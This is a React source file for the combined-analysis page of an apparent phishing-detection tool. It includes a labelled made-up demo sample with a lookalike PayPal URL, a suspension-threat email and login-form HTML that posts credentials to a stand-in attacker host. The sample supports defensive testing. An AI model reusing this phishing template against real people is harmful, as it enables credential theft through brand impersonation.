import { useState } from 'react'
import { analyzeMultimodal, checkImage } from '../api'
import { ErrorBox, FusionPanel, ModalityCard, PageTitle, Spinner } from '../components'
import { buttonCls, inputCls } from '../styles'
import type { AnalysisReport } from '../types'
import { useRequest } from '../useRequest'

export default function CombinedPage() {
  const [url, setUrl] = useState('')
  const [save, setSave] = useState(true)
  const [subject, setSubject] = useState('')
  const [body, setBody] = useState('')
  const [html, setHtml] = useState('')
  const [file, setFile] = useState<File | null>(null)
  const [fileError, setFileError] = useState<string | null>(null)
  const req = useRequest<AnalysisReport>()
  const nothing = !url.trim() && !subject.trim() && !body.trim() && !html.trim() && !file

  function fillExample() {
    // MADE-UP sample text for trying the tool. Not a real message or site.
    setUrl('http://paypa1-secure-login.xyz/signin')
    setSubject('Urgent: your account will be suspended')
    setBody('Dear customer, your account will be suspended within 24 hours. Please verify your account and enter your password here.')
    setHtml('<html><head><title>PayPal - Log in</title></head><body><h1>PayPal</h1><form action="http://collector-evil.net/post.php" method="post"><input type="text" name="email"><input type="password" name="password"><button>Log in</button></form></body></html>')
  }

  return (
    <div>
      <PageTitle
        title="Combined analysis"
        subtitle="Provide any combination of inputs. Leave out what you do not have: missing evidence lowers confidence and is never treated as safe."
      />
      <form
        className="space-y-3"
        onSubmit={(e) => {
          e.preventDefault()
          void req.run(() => analyzeMultimodal({ url, subject, body, html, screenshot: file, save }))
        }}
      >
        <button type="button" onClick={fillExample} className="text-sm text-sky-400 underline">
          Fill with a made-up example
        </button>

        <label className="block text-sm text-slate-300" htmlFor="c-url">URL</label>
        <input id="c-url" className={inputCls} value={url} onChange={(e) => setUrl(e.target.value)} maxLength={2048} />

        <label className="block text-sm text-slate-300" htmlFor="c-subject">Email subject</label>
        <input id="c-subject" className={inputCls} value={subject} onChange={(e) => setSubject(e.target.value)} maxLength={998} />

        <label className="block text-sm text-slate-300" htmlFor="c-body">Email body</label>
        <textarea id="c-body" className={`${inputCls} h-32`} value={body} onChange={(e) => setBody(e.target.value)} maxLength={200000} />

        <label className="block text-sm text-slate-300" htmlFor="c-html">
          Page HTML (optional). It is analysed as text, never displayed or run.
        </label>
        <textarea id="c-html" className={`${inputCls} h-32 font-mono text-xs`} value={html} onChange={(e) => setHtml(e.target.value)} maxLength={500000} />

        <label className="block text-sm text-slate-300" htmlFor="c-shot">Screenshot (optional)</label>
        <input
          id="c-shot"
          type="file"
          accept="image/png,image/jpeg,image/webp"
          className="block text-sm text-slate-300"
          onChange={(e) => {
            const f = e.target.files?.[0] ?? null
            const problem = f ? checkImage(f) : null
            setFileError(problem)
            setFile(problem ? null : f)
          }}
        />
        {fileError && <p className="text-sm text-red-300">{fileError}</p>}

        <label className="flex items-center gap-2 text-sm text-slate-300">
            <input type="checkbox" checked={save} onChange={(e) => setSave(e.target.checked)} />
                Save the findings to history. The text, HTML and image you entered are never saved, and
                    URL query strings are removed.
        </label>

        <button className={buttonCls} disabled={req.loading || nothing}>
          Analyze
        </button>
      </form>

      <Spinner show={req.loading} />
      <ErrorBox error={req.error} requestId={req.requestId} />

      {req.data && (
        <div className="mt-6">
          <FusionPanel fusion={req.data.fusion} summary={req.data.summary} action={req.data.recommended_action} />
          <h2 className="mt-6 text-lg font-semibold text-white">Findings by module</h2>
          {req.data.modalities.map((m) => (
            <ModalityCard key={m.modality} r={m} />
          ))}
          <p className="mt-4 text-xs text-slate-500">
            Analysis {req.data.analysis_id} · {new Date(req.data.created_at).toLocaleString()} ·
            versions: {Object.entries(req.data.model_versions).map(([k, v]) => `${k} ${v}`).join(', ')}
          </p>
        </div>
      )}
    </div>
  )
}